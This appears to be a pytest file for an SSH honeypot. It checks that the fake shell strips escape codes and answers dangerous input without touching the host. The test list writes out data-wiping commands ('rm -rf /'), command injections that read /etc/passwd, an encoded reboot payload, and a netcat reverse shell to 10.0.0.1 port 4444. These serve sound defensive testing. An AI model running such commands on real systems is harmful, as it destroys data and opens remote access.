import pytest
from core.isolation import SandboxGuard
from services.ssh_honeypot import SSHHoneypotServer
from core.database import DatabaseManager

def test_sandbox_input_sanitization():
    raw_input = "\x1b[31mrm -rf / --no-preserve-root\x1b[0m\r\n"
    cleaned = SandboxGuard.sanitize_input(raw_input)
    assert "\x1b" not in cleaned
    assert "rm -rf / --no-preserve-root" in cleaned

def test_zero_host_execution_fake_shell(tmp_path):
    db_path = str(tmp_path / "test_honeypot.db")
    db = DatabaseManager(db_path)
    server = SSHHoneypotServer(db)

    # Attempt dangerous command injections
    malicious_cmds = [
        "rm -rf /",
        "; cat /etc/passwd",
        "$(whoami)",
        "eval(base64_decode('aW1wb3J0IG9z')); os.system('reboot')",
        "| nc -e /bin/sh 10.0.0.1 4444"
    ]

    for cmd in malicious_cmds:
        res = server._execute_fake_cmd(cmd, "/root", {"/root": ["backup.tar.gz"]})
        # Assert response is safely handled string without executing anything on real OS
        assert isinstance(res, str)
        # Ensure no unhandled exception occurred
